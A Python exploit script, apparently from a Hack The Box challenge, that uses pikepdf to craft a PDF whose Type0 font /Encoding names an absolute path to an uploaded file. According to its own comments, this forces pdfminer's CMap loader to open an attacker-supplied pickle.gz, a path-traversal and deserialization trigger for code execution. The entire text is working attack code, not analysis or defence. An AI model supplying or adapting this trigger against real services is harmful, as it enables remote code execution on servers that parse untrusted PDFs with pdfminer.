#!/usr/bin/env python3
import pikepdf
from pikepdf import Dictionary, Array, Name, String

CMAP_PATH = "/var/www/research.bedside.htb/uploads/malicious"

pdf = pikepdf.new()

# --- Content stream: must actually render text with the font so
#     pdfminer is forced to resolve its Encoding (lazy-loaded CMaps
#     are only touched when a glyph needs decoding). ---
content = b"BT /F1 24 Tf 100 700 Td (AA) Tj ET"

page = pdf.add_blank_page(page_size=(612, 792))

# --- Descendant CIDFont (the actual glyph-bearing font) ---
descendant_font = pdf.make_indirect(Dictionary(
    Type=Name.Font,
    Subtype=Name.CIDFontType2,
    BaseFont=Name("/Helvetica"),
    CIDSystemInfo=Dictionary(
        Registry=String("Adobe"),
        Ordering=String("Identity"),
        Supplement=0,
    ),
    DW=1000,
    CIDToGIDMap=Name.Identity,
))

# --- Type0 composite font: THIS is what pdfminer's CMapDB loader
#     actually inspects. /Encoding here is the CMap name it will
#     try to open as <name>.pickle.gz ---
font = pdf.make_indirect(Dictionary(
    Type=Name.Font,
    Subtype=Name.Type0,
    BaseFont=Name("/Helvetica"),
    Encoding=Name(f"/{CMAP_PATH.lstrip('/')}"),
    DescendantFonts=Array([descendant_font]),
))

page.Resources = Dictionary(
    Font=Dictionary(F1=font)
)

page.Contents = pdf.make_stream(content)

pdf.save('triggerFinal.pdf')
print("Wrote triggerFinal.pdf")
